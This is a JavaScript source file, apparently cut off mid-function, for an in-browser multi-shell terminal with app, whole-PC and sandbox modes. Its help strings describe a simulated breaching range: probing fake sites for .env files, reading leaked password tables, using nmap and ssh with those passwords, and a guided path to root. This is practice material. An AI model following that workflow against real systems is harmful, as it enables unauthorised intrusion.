/* The app's own bash shell: the same file-system engine the terminal sandboxes use, mounted on Moundshroud's whole
   source tree and nothing else. The disk comes from /api/appedit/shell, which lists every file the app is built from —
   the page, the server, the tests, the Electron desktop shell, and the third-party libraries under web/vendor. The list
   is small, so opening the shell is instant; contents arrive in batches right after (and on demand for a file asked
   for before its batch has landed). No file is refused for its size: a large library simply arrives in its own
   request, and a picture or model comes back as a one-line marker. After every command the tree is diffed and the
   differences are written back through /api/appedit/*, which keeps the previous version of each file.
   The full mcode harness (web/js/terminal-playground-mcode.js) lives here too: /code, /swarm, /whip, /tool, /rule,
   /model and the rest all drive this shell, so an agent works on the same app files you do. */
(function () {
  const API = '/api/appedit/';
  const PREFIX = 'app/';
  const MONO = 'font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace';
  const esc = s => String(s).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));

  let wrap = null, panel = null, out = null, inp = null, promptEl = null, room = null, lines = [], hist = [], hi = 0, busy = false, repl = null;
  let snapshot = { files: {}, dirs: [] };
  /* Your own typing gets its own colour, so a command is never mistaken for output. Saved for this shell. */
  let userColor = '#7fd1ff', manual = null, tabComplete = null;
  const COLOR_KEY = 'aeshell_user_color';
  const SHELL_KEY = 'aeshell_shell_type';
  /* All PC shell types that moundshell can host. Extra OS shells installed on this PC (PowerShell 7, WSL, Zsh, Fish)
     are merged in automatically from /api/appedit/shell?meta=1 or /api/pcshell/shells. */
  const DEFAULT_SHELLS = [
    { id: 'bash', name: 'Bash / Linux', icon: '🐧', family: 'bash', available: true },
    { id: 'powershell', name: 'PowerShell', icon: '🪟', family: 'powershell', available: true },
    { id: 'cmd', name: 'Command Prompt', icon: '⌨️', family: 'cmd', available: true },
    { id: 'zsh', name: 'Zsh / macOS', icon: '🍎', family: 'zsh', available: true },
    { id: 'sh', name: 'POSIX sh', icon: '🐚', family: 'bash', available: true },
    /* every command from every other shell, on one terminal: bash & zsh tools, Command Prompt, PowerShell and the
       macOS tools, all against the same files */
    { id: 'all', name: 'MoundShell (all shells)', icon: '🌐', family: 'all', available: true }
  ];
  let shellType = 'bash';
  let scopeMode = 'app'; /* 'app' = Moundshroud app only · 'sandbox' = expansive fake PC sandbox · 'pc' = user's whole PC */
  const SANDBOX_WORLD_KEY = 'aeshell_sandbox_world';
  const SANDBOX_SEEDS_KEY = 'aeshell_sandbox_seeds';
  const SANDBOX_DIFF_KEY = 'aeshell_sandbox_diff';
  const WATCH_UPDATES_KEY = 'aeshell_watch_updates';
  const VALID_SANDBOX_DIFFS = ['easy', 'normal', 'hard', 'expert', 'random'];
  let sandboxWorld = 'drama'; /* 'drama' | 'mystery' | 'breach' */
  let sandboxSeeds = { drama: 48219, mystery: 77104 };
  let sandboxDiffs = { drama: 'normal', mystery: 'normal' }; /* 'easy' | 'normal' | 'hard' | 'expert' | 'random' */
  let watchUpdates = { app: true, pc: true };
  try {
    const sw = localStorage.getItem(SANDBOX_WORLD_KEY);
    if (sw === 'drama' || sw === 'mystery' || sw === 'breach') sandboxWorld = sw;
    const ss = JSON.parse(localStorage.getItem(SANDBOX_SEEDS_KEY) || 'null');
    if (ss && typeof ss === 'object') {
      if (ss.drama) sandboxSeeds.drama = parseInt(ss.drama, 10) || 48219;
      if (ss.mystery) sandboxSeeds.mystery = parseInt(ss.mystery, 10) || 77104;
    }
    const sd = JSON.parse(localStorage.getItem(SANDBOX_DIFF_KEY) || 'null');
    if (sd && typeof sd === 'object') {
      if (VALID_SANDBOX_DIFFS.includes(sd.drama)) sandboxDiffs.drama = sd.drama;
      if (VALID_SANDBOX_DIFFS.includes(sd.mystery)) sandboxDiffs.mystery = sd.mystery;
    }
    const wu = JSON.parse(localStorage.getItem(WATCH_UPDATES_KEY) || 'null');
    if (wu && typeof wu === 'object') {
      if (typeof wu.app === 'boolean') watchUpdates.app = wu.app;
      if (typeof wu.pc === 'boolean') watchUpdates.pc = wu.pc;
    }
  } catch (e) { }
  const inBreachSandbox = () => scopeMode === 'sandbox' && sandboxWorld === 'breach';
  const breachMovedMsg = cmdName =>
    '⚔️ `' + (cmdName || 'breach') + '` has moved to the Breaching Sandbox! Switch to 🏝 Sandbox → ⚔️ Breaching Sandbox (or run `sandbox breach`) to use breaching commands.';
  let sandboxData = null;
  let sandboxRoom = null;
  let sandboxUnlocked = new Set();
  let sandboxDiscovered = new Set();
  let appRoomBackup = null;
  const sandboxStore = () => (typeof window !== 'undefined' && window.MoundSandboxStore) || (typeof A !== 'undefined' && A && A.flagStore) || null;
  const sandboxMedia = () => (typeof window !== 'undefined' && window.MoundSandboxMedia) || null;
  let pcShellsInfo = null;
  let pcCwd = '';
  let pcBusy = false;
  let pcUpdateSeq = -1;
  const pcSessionId = 'moundshell-' + Math.random().toString(36).slice(2, 10);

  function availableShells() {
    const out = [], seen = new Set();
    const detected = pcShellsInfo && Array.isArray(pcShellsInfo.shells) ? pcShellsInfo.shells : [];
    const byId = new Map(detected.map(s => [String(s.id || '').toLowerCase(), s]));
    for (const def of DEFAULT_SHELLS) {
      const hit = byId.get(def.id);
      out.push(hit ? Object.assign({}, def, hit) : Object.assign({}, def));
      seen.add(def.id);
    }
    for (const extra of detected) {
      const id = String(extra && extra.id || '').toLowerCase();
      if (!id || seen.has(id)) continue;
      seen.add(id);
      out.push(Object.assign({ icon: '💻', family: id === 'pwsh' ? 'powershell' : id === 'cmd' ? 'cmd' : id === 'zsh' ? 'zsh' : 'bash' }, extra));
    }
    return out;
  }
  const shellMeta = id => {
    const want = String(id || shellType || 'bash').toLowerCase();
    return availableShells().find(s => s.id === want) || DEFAULT_SHELLS[0];
  };
  const shellFamily = id => {
    const want = String(id || shellType || 'bash').toLowerCase();
    if (want === 'all') return 'all';
    if (want === 'powershell' || want === 'pwsh') return 'powershell';
    if (want === 'cmd') return 'cmd';
    if (want === 'zsh') return 'zsh';
    return 'bash';
  };
  const isWinFamily = id => { const f = shellFamily(id); return f === 'powershell' || f === 'cmd'; };
  const roomShellId = id => shellFamily(id);
  const shellDisplayName = id => shellMeta(id).name;

  /* Who the shell is signed in as. kali@pentest exists only while the Cyber Desktop's VM is running: with the VM off
     the shell is always moundshroud@moundshroud, and `pentest` says why it cannot switch. Turning the VM on never
     changes an open shell — a restart, or opening the shell again, signs in as kali@pentest. */
  let pentestUser = false, userTimer = null;
  const vmRunning = () => { try { return !!(typeof A !== 'undefined' && A.cyberExtras && A.cyberExtras.state && A.cyberExtras.state.running); } catch (e) { return false; } };
  const pentestActive = () => pentestUser && vmRunning();
  const shellIdentity = () => {
    if (pentestActive()) return 'kali@pentest';
    const st = sandboxStore();
    const crown = (st && st.owns && st.owns('master_key')) ? '👑 ' : '';
    if (scopeMode === 'sandbox') {
      const badge = st && st.activeBadge ? st.activeBadge() : null;
      if (badge && badge.id !== 'default') return crown + badge.label;
      return crown + (sandboxWorld === 'mystery' ? 'detective@mystery' : 'moundshroud@sandbox');
    }
    if (st && st.activeBadge) {
      const b = st.activeBadge();
      if (b && b.id !== 'default') return crown + b.label;
    }
    return crown + 'moundshroud@moundshroud';
  };
  /* what the app looks like on disk, so files that appear or change outside this shell can be pulled in */
  let known = new Map(), sig = '', timer = null, syncing = false, quietUntil = 0;
  const SYNC_MS = 8000;
  /* files whose text has not arrived yet: rel -> { size, text }. Preloading walks this map in small batches. */
  const pending = new Map();
  let preloading = false, mcode = null, maxed = false, minimized = false;
  /* files staged for the next git commit (the store behind MoundHub does the committing) */
  let staged = new Set();

  const paint = () => {
    if (!out) return;
    const who = panel && panel.querySelector('#aeshellwho');
    if (who) who.textContent = shellIdentity();
    MoundShellView.transcript(out, lines, userColor, esc);
  };
  /* Every line the terminal prints is also kept in this log. `clear`, Ctrl+L and mcode's /new only wipe what is on the
     screen or the conversation in mcode — never this — so mcode can still be told what this session has already run. */
  const sessionLog = [];
  const remember = line => { sessionLog.push(line); if (sessionLog.length > 400) sessionLog.splice(0, sessionLog.length - 400); };
  /* anything printed after a clear means the screen is worth keeping again */
  const say = s => { screenCleared = false; const line = { k: 'out', t: String(s) }; lines.push(line); remember(line); };
  const status = s => { screenCleared = false; const line = { k: 'dim', t: '  · ' + s }; lines.push(line); remember(line); };
  const typed = s => { screenCleared = false; const line = { k: 'cmd', t: String(s) }; lines.push(line); remember(line); };
  const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

  /* The transcript outlives the window. Closing the shell and opening it again shows every line it had, exactly where
     it was left; only Clear, Ctrl+L and the `clear` command take it away, and those put the starting text back rather
     than leaving a blank screen. */
  const MAX_SCROLLBACK = 5000;
  let savedLines = null, screenCleared = false;
  const startingLines = () => {
    const fam = shellFamily();
    const meta = shellMeta();
    const header = scopeMode === 'pc'
      ? 'moundshell — ' + meta.name + ' running on your whole PC (' + (pcCwd || (pcShellsInfo && pcShellsInfo.homeDir) || 'your home folder') + ').'
      : fam === 'powershell'
        ? 'moundshell — ' + meta.name + ' against this app only. You start inside C:\\app, so paths are web\\js, lib, server.js …'
        : fam === 'cmd'
          ? 'moundshell — ' + meta.name + ' against this app only. You start inside C:\\app, so paths are web\\js, lib, server.js …'
          : 'moundshell — ' + (shellType === 'bash' ? 'bash' : meta.name) + ' against this app only. You start inside ~/app, so paths are web/js, lib, server.js …';
    const tryLine = fam === 'powershell'
      ? 'Try: Get-ChildItem · Get-Content server.js -TotalCount 20 · Select-String "terminal" web\\js\\moundshell.js · Get-Process | Sort-Object CPU -Descending · Set-Location lib'
      : fam === 'cmd'
        ? 'Try: dir · dir /s /b web\\js · type server.js · findstr /i "terminal" web\\js\\moundshell.js · tasklist · ipconfig · cd lib'
        : fam === 'zsh'
          ? 'Try: sw_vers · brew list · ls -la web/js · mdfind terminal · echo hi | pbcopy && pbpaste · setopt · whence -v ls · cd lib'
          : fam === 'all'
            ? 'Try: ls · dir · type server.js · Get-ChildItem · Get-Content server.js · findstr /i "terminal" web/js · sw_vers · grep -rn "terminal" web/js · cd lib'
            : 'Try: ls · ls -la web/js · cat server.js | head -20 · grep -rn "terminal" web/js · cd lib';
    return [
      header,
      tryLine,
      'mcode harness: /chat <question> · /code <task> · /swarm · /model · /tool · /rule · /whip · help',
      'pentest switches this shell between moundshroud@moundshroud and kali@pentest — the Pentest user needs the Cyber VM running.',
      '· Use the Shell dropdown above to switch between Bash, PowerShell, Command Prompt, Zsh / macOS, POSIX sh, ⚡ MoundShell (all shells) and any other shell on this PC; toggle App only / Whole PC to control either this app or your whole PC.',
      '· 🌐 MoundShell (all shells) is every shell at once: `ls` and `grep`, `dir` and `certutil`, `Get-ChildItem` and `Select-String`, `brew` and `sw_vers` all answer here, against the same files. `help` opens one manual listing every command from every shell.',
      '· The ❓ Help button (or typing help) opens every command for the active shell in plain words, with a playground inside it.',
      '· Your commits are kept at https://moundhub.com — open the Browser tab and type that address to browse them.',
      '· `git status`, `git add -A`, `git commit -m "…"` and `git push` save what you made here; it appears on MoundHub.',
      '· `browser` shows the libraries the Browser holds on this PC · `browser read 1` reads one · `breach 1` simulates\n  breaking into it on invented hosts, entirely inside this page.',
      '· `paths` lists what a tester tries on a website (robots.txt, the .env, /login, the hidden staff folder) and\n  `paths <host>` prints the same list as addresses for a site on the Cyber Desktop\'s fake internet.',
      '· Every fake website leaks its accounts at /dump/users.csv (names, e-mails, session IPs, passwords): `leaked <host>` prints the table.\n  Plug an IP into `nmap <ip>`, then `ssh user@<ip>` with the leaked password — the PC opens with its own files, work secrets and personal secrets.\n  `exit` comes back to this shell.',
      '· `guide` walks you through that breach step by step — scope, recon, injection, a shell, root, the report — with\n  the exact commands for your target. guide next moves on; guide list shows the ladder.',
      '· `juice start` runs OWASP Juice Shop on this PC and `juice guide` walks the site itself; `app` drives the whole\n  app (tabs, theme, notes, chat, settings, games) and `tools` runs every Toolkit tool from here.',
      '· `langs` lists the languages this shell really runs: `python3 script.py`, `python3` (a >>> REPL), `node -e`, `sqlite3 "SELECT…"`\n  and Scheme/Prolog/Forth/BASIC — all inside sealed sandboxes in this page, never on the PC and never on the network.',
      '· Every fake website, Browser library and Open Range PC hides a `FLAG{...}`: type  solve FLAG{...}  and it pays the\n  Cyber Desktop practice bank. `solve` alone says where the flags are; `range` lists endless practice PCs to breach.'
    ].map(t => ({ k: t.startsWith('· The ❓') ? 'dim' : 'out', t }));
  };
  /* clearing the screen never leaves it empty: the starting text is what a fresh shell shows */
  function resetScreen() {
    savedLines = null;
    screenCleared = true;
    lines = startingLines();
    paint();
    if (promptEl) promptEl.textContent = promptText();
    if (inp) inp.focus();
  }

  const cwdParts = () => {
    let p = [];
    try {
      const v = room && room.cwdPath ? room.cwdPath() : [];
      if (Array.isArray(v)) p = v.slice();
      else p = String(v || '').replace(/^[A-Za-z]:/, '').replace(/\\/g, '/').split('/').filter(Boolean);
    } catch (e) { p = []; }
    return p[0] && (p[0].toLowerCase() === 'app' || p[0].toLowerCase() === 'sandbox') ? p.slice(1) : p;
  };
  const inAppCwd = () => {
    try {
      const v = room && room.cwdPath ? room.cwdPath() : [];
      if (Array.isArray(v)) return String(v[0] || '').toLowerCase() === 'app';
      const norm = String(v || '').replace(/^[A-Za-z]:/, '').replace(/\\/g, '/');
      return /^\/?app(?:\/|$)/i.test(norm);
    } catch (e) { return true; }
  };
  const promptText = () => {
    if (repl) return repl.prompt;
    if (pcSession) return pcSession.prompt();
    if (breach) return breach.prompt();
    if (mcode && mcode.open && mcode.open()) return mcode.prompt();
    const fam = shellFamily();
    /* the prompt carries the network mode, so `ip a` is never the only way to see where traffic is pretending to go */
    const net = (() => {
      try {
        if (!A.tor) return '';
        return (A.tor.on ? ' [tor]' : '') + (A.tor.vpn.on ? ' [vpn:' + A.tor.vpn.cc + ']' : '');
      } catch (e) { return ''; }
    })();
    if (scopeMode === 'pc') {
      const where = pcCwd || (pcShellsInfo && pcShellsInfo.homeDir) || '~';
      if (fam === 'powershell') return 'PS ' + where + net + '> ';
      if (fam === 'cmd') return where + net + '>';
      const user = (pcShellsInfo && pcShellsInfo.user) || 'user';
      const host = shellType === 'wsl' ? 'wsl' : ((pcShellsInfo && pcShellsInfo.hostname) || 'pc');
      return fam === 'zsh' ? user + '@' + host + ' ' + where + net + ' % ' : user + '@' + host + ':' + where + net + '$ ';
    }
    const parts = cwdParts();
    if (scopeMode === 'sandbox') {
      const rootName = sandboxWorld === 'mystery' ? 'case' : 'sandbox';
      if (fam === 'powershell') {
        const winPath = 'C:\\' + rootName + (parts.length ? '\\' + parts.join('\\') : '');
        return 'PS ' + winPath + net + '> ';
      }
      if (fam === 'cmd') {
        const winPath = 'C:\\' + rootName + (parts.length ? '\\' + parts.join('\\') : '');
        return winPath + net + '>';
      }
      const shown = '~/' + rootName + (parts.length ? '/' + parts.join('/') : '');
      return fam === 'zsh' ? shellIdentity() + ' ' + shown + net + ' % ' : shellIdentity() + ':' + shown + net + '$ ';
    }
    const inApp = inAppCwd();
    if (fam === 'powershell') {
      const winPath = inApp ? 'C:\\app' + (parts.length ? '\\' + parts.join('\\') : '') : 'C:\\' + parts.join('\\');
      return 'PS ' + winPath + net + '> ';
    }
    if (fam === 'cmd') {
      const winPath = inApp ? 'C:\\app' + (parts.length ? '\\' + parts.join('\\') : '') : 'C:\\' + parts.join('\\');
      return winPath + net + '>';
    }
    const shown = inApp ? '~/app' + (parts.length ? '/' + parts.join('/') : '')
      : parts.length ? '/' + parts.join('/') : '~';
    return fam === 'zsh' ? shellIdentity() + ' ' + shown + net + ' % ' : shellIdentity() + ':' + shown + net + '$ ';
  };

  function renderShellSelect() {
    const sel = wrap && wrap.querySelector ? wrap.querySelector('#aeshelltype') : null;
    if (!sel) return;
    shellType = MoundShellView.shellSelect(sel, availableShells(), shellType, scopeMode, esc);
  }

  function applyShellTheme() {
    if (!panel) return;
    const st = sandboxStore();
    const active = st && st.activeTheme ? st.activeTheme() : null;
    MoundShellView.theme(panel, active?.cls);
  }

  function syncChrome() {
    if (!wrap) return;
    const meta = shellMeta();
    const fam = shellFamily();
    const isPc = scopeMode === 'pc';
    const isSb = scopeMode === 'sandbox';
    const interactiveButton = wrap.querySelector('#aeshellinteractive');
    if (interactiveButton) interactiveButton.hidden = !isPc;
    const st = sandboxStore();
    renderShellSelect();
    applyShellTheme();
    const badge = wrap.querySelector('#aeshellbadge');
    if (badge) {
      const dObj = sandboxWorld !== 'breach' && sandboxData && sandboxData.difficulty;
      const dTag = dObj ? (' · ' + dObj.icon + ' ' + dObj.name) : '';
      const sbName = sandboxWorld === 'mystery' ? 'Murder Mystery' : sandboxWorld === 'breach' ? 'Breaching Sandbox' : 'Drama PC';
      badge.textContent = (meta.icon ? meta.icon + ' ' : '') + meta.name + ' · ' + (isPc ? 'Whole PC' : isSb ? ('Sandbox · ' + sbName + dTag) : 'App only');
      badge.classList.toggle('aeshell-badge-pc', isPc);
      badge.classList.toggle('aeshell-badge-sb', isSb);
    }
    const watchBtn = wrap.querySelector('#aeshellwatch');
    if (watchBtn) {
      const showWatch = !isSb;
      watchBtn.hidden = !showWatch;
      watchBtn.style.display = showWatch ? '' : 'none';
      if (showWatch) {
        const modeKey = isPc ? 'pc' : 'app';
        const on = !!watchUpdates[modeKey];
        watchBtn.textContent = (on ? '🔔 ' : '🔕 ') + (isPc ? 'PC updates: ' : 'App changes: ') + (on ? 'ON' : 'OFF');
        watchBtn.setAttribute('aria-pressed', String(on));
        watchBtn.classList.toggle('on', on);
        watchBtn.title = isPc
          ? (on ? 'Live PC update notices (files, drives, network & app) are ON — click to hide them' : 'Live PC update notices are OFF — click to show them again')
          : (on ? 'Live app file-change notices are ON — click to hide them' : 'Live app file-change notices are OFF — click to show them again');
      }
    }
    const scopeBtn = wrap.querySelector('#aeshellscope');
    if (scopeBtn) {
      scopeBtn.textContent = '📦 App only';
      scopeBtn.setAttribute('aria-pressed', String(scopeMode === 'app'));
      scopeBtn.classList.toggle('on', scopeMode === 'app');
    }
    const sbBtn = wrap.querySelector('#aeshellscope-sandbox');
    if (sbBtn) {
      sbBtn.setAttribute('aria-pressed', String(isSb));
      sbBtn.classList.toggle('on', isSb);
    }
    const pcBtn = wrap.querySelector('#aeshellscope-pc');
    if (pcBtn) {
      pcBtn.setAttribute('aria-pressed', String(isPc));
      pcBtn.classList.toggle('on', isPc);
      pcBtn.classList.toggle('aeshell-scope-pc', isPc);
    }
    const sbBar = wrap.querySelector('#aeshellsandboxbar');
    if (sbBar) {
      sbBar.hidden = !isSb;
      sbBar.style.display = isSb ? 'flex' : 'none';
      const wDrama = sbBar.querySelector('[data-sbworld="drama"]');
      const wMyst = sbBar.querySelector('[data-sbworld="mystery"]');
      const wBreach = sbBar.querySelector('[data-sbworld="breach"]');
      const isBreachW = sandboxWorld === 'breach';
      if (wDrama) wDrama.classList.toggle('on', sandboxWorld === 'drama');
      if (wMyst) wMyst.classList.toggle('on', sandboxWorld === 'mystery');
      if (wBreach) wBreach.classList.toggle('on', isBreachW);
      MoundShellSandboxControls.render(sbBar, {
        available: !isBreachW,
        seed: sandboxSeeds[sandboxWorld],
        difficulty: sandboxDiffs[sandboxWorld],
        rolled: sandboxData?.difficulty
      });
      const ptsEl = sbBar.querySelector('#aeshellpts');
      if (ptsEl) {
        const pts = st && st.points ? st.points() : 0;
        const found = (st && sandboxData) ? st.foundFlagsFor(sandboxWorld, sandboxData.seed).size : 0;
        const tot = (sandboxData && sandboxData.flags) ? sandboxData.flags.length : 0;
        ptsEl.textContent = '🚩 ' + pts + ' pts' + (tot ? ' (' + found + '/' + tot + ' found)' : '');
      }
    }
    const desc = wrap.querySelector('#aeshelldesc');
    if (desc) {
      desc.innerHTML = isPc
        ? '<b>' + esc(meta.name) + '</b> running on <b>your whole PC</b> · real files, programs &amp; commands · Ctrl+C stops a running command'
        : isSb
          ? '<b>' + esc(meta.name) + ' Sandbox</b> · ' + (sandboxWorld === 'mystery'
            ? '🩸 <b>Murder Mystery</b> — inspect files &amp; photos, then <code>accuse &lt;name&gt;</code>'
            : sandboxWorld === 'breach'
              ? '⚔️ <b>Breaching Sandbox</b> — <code>breach</code>, <code>targets</code>, <code>range</code>, <code>guide</code>, <code>paths</code>, <code>juice</code>, <code>solve</code>'
              : '🔥 <b>Drama PC</b> — <code>open &lt;photo&gt;</code>, <code>unlock &lt;vault&gt; &lt;pw&gt;</code>, <code>flag FLAG{...}</code>')
          : '<b>' + esc(meta.name) + '</b>, with this app as the only disk · your repositories live at <b>https://moundhub.com</b> — open the Browser or run git here';
    }
    const foot = wrap.querySelector('#aeshellfoot');
    if (foot) {
      foot.textContent = isPc
        ? 'Whole PC mode (' + meta.name + '): commands execute directly on your computer with your user account. Toggle PC updates on/off in the toolbar.'
        : isSb
          ? (sandboxWorld === 'breach'
            ? 'Breaching Sandbox (' + meta.name + '): simulated engagements against fake websites, Browser libraries, Open Range PCs & Juice Shop — isolated from App & Whole PC modes.'
            : 'Sandbox mode (' + meta.name + ' · Seed #' + (sandboxSeeds[sandboxWorld] || 0) + '): full fake PC with 20+ viewable photos, locked vaults & every shell. Spend Flag Points on The Hidden Wiki → Flag Bazaar!')
          : 'App only mode (' + meta.name + '): mounted on ~/app only. Toggle App changes on/off in the toolbar; nothing outside this app can be touched.';
    }
    if (inp) {
      inp.placeholder = isPc
        ? meta.name + ' (Whole PC): run any command on your PC · Tab completes · updates on|off · Ctrl+C stops · Ctrl+L clears'
        : isSb
          ? (sandboxWorld === 'mystery'
            ? 'Murder Mystery Sandbox: case · suspects · open Evidence_Photos/... · unlock ... · accuse <name> · flag FLAG{...} · shop · Tab completes'
            : sandboxWorld === 'breach'
              ? 'Breaching Sandbox: breach [target|web|virus|current|juice] · targets · range · guide · paths · solve FLAG{...} · Tab completes'
              : 'Drama PC Sandbox: ls -la · open Pictures/CameraRoll/... · exif ... · unlock ... · flag FLAG{...} · shop · Tab completes')
          : fam === 'all'
            ? 'MoundShell (all shells): ls · cat · grep · dir · type · findstr · Get-ChildItem · Get-Process · brew · sw_vers — every shell’s commands in one terminal · Tab completes · help lists them all'
            : fam === 'powershell'
            ? 'PowerShell: Get-ChildItem, Get-Content, Select-String, Get-Process … · Tab completes · mcode: /chat, /code, /swarm, help · ↑ history · Ctrl+L clears · Ctrl+T toggles'
            : fam === 'cmd'
              ? 'Command Prompt: dir, type, findstr, tasklist, ipconfig, certutil … · Tab completes · mcode: /chat, /code, /swarm, help · ↑ history · Ctrl+L clears · Ctrl+T toggles'
              : fam === 'zsh'
                ? 'zsh (macOS): sw_vers, brew, mdfind, pbcopy, setopt, ls, cat, grep … · Tab completes · mcode: /chat, /code, /swarm, help · ↑ history · Ctrl+L clears · Ctrl+T toggles'
                : 'bash: ls, cat, grep … · Tab completes · mcode harness: /chat, /code, /swarm, /model, help · ↑ history · / then Enter lists every mcode command · Ctrl+L clears · Ctrl+T opens or hides · Esc closes';
    }
    const resetBtn = wrap.querySelector('#aeshellreset');
    const reloadBtn = wrap.querySelector('#aeshellreload');
    if (resetBtn) resetBtn.style.display = (isPc || isSb) ? 'none' : '';
    if (reloadBtn) reloadBtn.style.display = (isPc || isSb) ? 'none' : '';
    const who = panel && panel.querySelector('#aeshellwho');
    if (who) who.textContent = shellIdentity();
    if (promptEl) promptEl.textContent = promptText();
  }

  function buildSandboxRoom(shId, filesObj, relParts) {
    const rShell = roomShellId(shId);
    const isWin = isWinFamily(shId);
    const prefixed = {};
    for (const [k, v] of Object.entries(filesObj || {})) {
      const clean = String(k || '').replace(/^\/+/, '');
      prefixed[clean.startsWith('sandbox/') ? clean : 'sandbox/' + clean] = v;
    }
    const built = window.TerminalPuzzles.buildCustomFileRoom({
      shell: rShell,
      files: prefixed,
      title: sandboxData ? sandboxData.title : 'MoundShell Sandbox PC',
      brief: '',
      difficulty: 'insane',
      machine: machineInfo(),
      history: () => hist.slice()
    });
    built.run('cd sandbox');
    if (Array.isArray(relParts) && relParts.length) {
      const sub = relParts.join(isWin ? '\\' : '/');
      built.run('cd ' + sub);
    }
    if (built.cmds) {
      built.cmds.history = () => hist.map((cmd, i) => String(i + 1).padStart(5) + '  ' + cmd).join('\n');
    }
    wireBrowserCommands(built);
    return built;
  }

  function normalizeSandboxDiff(val) {
    const raw = String(val == null ? '' : val).trim().toLowerCase();
    const map = { '1': 'easy', '2': 'normal', '3': 'hard', '4': 'expert', rand: 'random', r: 'random' };
    const norm = map[raw] || raw;
    return VALID_SANDBOX_DIFFS.includes(norm) ? norm : null;
  }

  function buildBreachSandboxData() {
    return {
      world: 'breach',
      seed: 0,
      title: 'Breaching Sandbox',
      summary: 'Simulated red-team breaching range for fake websites, Browser libraries, Open Range PCs & OWASP Juice Shop.',
      files: {
        'BREACH_README.txt': [
          '========================================================================',
          '  ⚔️  MOUNDSHELL BREACHING SANDBOX',
          '========================================================================',
          '',
          'All in-app breaching & pentest range commands live here, isolated from',
          'App only and Whole PC modes:',
          '',
          '  breach [n|host|web|virus|current]  start a simulated breach engagement',
          '  breach juice                       launch OWASP Juice Shop target',
          '  breach end                         leave the active breach range',
          '  targets                            list all breachable sites & libraries',
          '  range                              list endless Open Range practice PCs',
          '  guide [target]                     step-by-step guided breach walkthrough',
          '  paths [host]                       suggest endpoints & wordlists to probe',
          '  solve FLAG{...}                    submit breach / website flags to Practice Bank',
          '  browser breach <host>              breach a Cyber Desktop Browser site',
          '',
          'Inside an active breach: nmap · whatweb · gobuster · nikto · curl · sqlmap · shell · sudo -l · loot · hint',
          '========================================================================'
        ].join('\n')
      },
      vaults: {},
      media: [],
      flags: []
    };
  }

  function leaveActiveBreach() {
    if (breach || breachItem || walk.on) {
      breach = null;
      breachItem = null;
      walk = { on: false, step: 0 };
      syncTargetHelp();
    }
  }

  function setWatchUpdates(mode, enabled, opts) {
    const o = opts || {};
    const key = mode === 'pc' ? 'pc' : 'app';
    const next = enabled === undefined ? !watchUpdates[key] : !!enabled;
    watchUpdates[key] = next;
    try { localStorage.setItem(WATCH_UPDATES_KEY, JSON.stringify(watchUpdates)); } catch (e) { }
    if (key === 'pc' && next) {
      pcUpdateSeq = -1;
      if (scopeMode === 'pc') syncFromDisk();
    } else if (key === 'app' && next && scopeMode === 'app') {
      syncFromDisk();
    }
    syncChrome();
    if (!o.silent) {
      const label = key === 'pc' ? 'PC update notices' : 'App change notices';
      const where = key === 'pc' ? 'Whole PC mode' : 'App only mode';
      status((next ? '🔔 ' : '🔕 ') + label + ' turned ' + (next ? 'ON' : 'OFF') + ' for ' + where + '.');
      paint();
    }
    return next;
  }

  function loadSandboxWorld(world, seed, opts) {
    const o = opts || {};
    const w = world === 'mystery' ? 'mystery' : world === 'breach' ? 'breach' : 'drama';
    if (w !== 'breach') leaveActiveBreach();
    sandboxWorld = w;
    try { localStorage.setItem(SANDBOX_WORLD_KEY, sandboxWorld); } catch (e) { }
    if (w === 'breach') {
      sandboxData = buildBreachSandboxData();
      sandboxUnlocked = new Set();
      sandboxDiscovered = new Set();
      sandboxRoom = buildSandboxRoom(shellType, sandboxData.files, []);
      if (scopeMode === 'sandbox') {
        room = sandboxRoom;
        snapshot = flat(room.snapshot().tree);
      }
      if (!o.silent) {
        status('⚔️ Loaded Breaching Sandbox — all in-app breaching & pentest range commands are active here.');
        status('Start with `targets`, `range`, `breach web`, `breach current`, `guide`, or `cat BREACH_README.txt`.');
        paint();
      }
      syncChrome();
      return sandboxData;
    }
    /* the seed typed or pasted is the seed used: only values outside 1..999999 are folded back into range */
    if (seed != null) {
      const n = Math.abs(parseInt(seed, 10)) || 48219;
      sandboxSeeds[w] = (n % 999999) || 1;
    }
    if (o.difficulty != null) {
      const nd = normalizeSandboxDiff(o.difficulty);
      if (nd) sandboxDiffs[w] = nd;
    }
    try {
      localStorage.setItem(SANDBOX_SEEDS_KEY, JSON.stringify(sandboxSeeds));
      localStorage.setItem(SANDBOX_DIFF_KEY, JSON.stringify(sandboxDiffs));
    } catch (e) { }
    const builder = w === 'mystery'
      ? (typeof window !== 'undefined' && window.MoundSandboxMystery)
      : (typeof window !== 'undefined' && window.MoundSandboxDrama);
    if (!builder || !builder.build) {
      status('Sandbox world engine is still loading.');
      return null;
    }
    sandboxData = builder.build(sandboxSeeds[w], sandboxDiffs[w]);
    /* the world reports the seed it really used, so the seed pill, the footer and the seed box always agree */
    if (sandboxData && sandboxData.seed) {
      sandboxSeeds[w] = sandboxData.seed;
      try { localStorage.setItem(SANDBOX_SEEDS_KEY, JSON.stringify(sandboxSeeds)); } catch (e) { }
    }
    sandboxUnlocked = new Set();
    sandboxDiscovered = new Set();
    sandboxRoom = buildSandboxRoom(shellType, sandboxData.files, []);
    if (scopeMode === 'sandbox') {
      room = sandboxRoom;
      snapshot = flat(room.snapshot().tree);
    }
    /* Seed-based Local AI enrichment: runs seamlessly in the background when a local LLM is configured,
       injecting brand-new seed-cached drama/mystery files without blocking the instant sandbox boot! */
    const activeSeed = sandboxData.seed;
    const activeDataRef = sandboxData;
    if (typeof builder.enrichWithAI === 'function') {
      builder.enrichWithAI(activeDataRef).then(added => {
        if (!added || sandboxData !== activeDataRef || sandboxData.seed !== activeSeed) return;
        const aiFiles = {};
        for (const [k, v] of Object.entries(activeDataRef.files || {})) {
          if (k.includes('AI_') || k.includes('00_BREAKING') || k.includes('00_Detective') || k.includes('anonymous_witness')) {
            aiFiles['sandbox/' + k] = v;
          }
        }
        if (sandboxRoom && sandboxRoom.applyFiles && Object.keys(aiFiles).length) {
          try { sandboxRoom.applyFiles(aiFiles, []); } catch (e) { }
        }
        if (scopeMode === 'sandbox' && !o.silent) {
          status('🤖 Local AI generated bespoke Seed #' + activeSeed + ' story files & twists! (Cached for this seed)');
          paint();
        }
        syncChrome();
      }).catch(() => { });
    }
    if (!o.silent) {
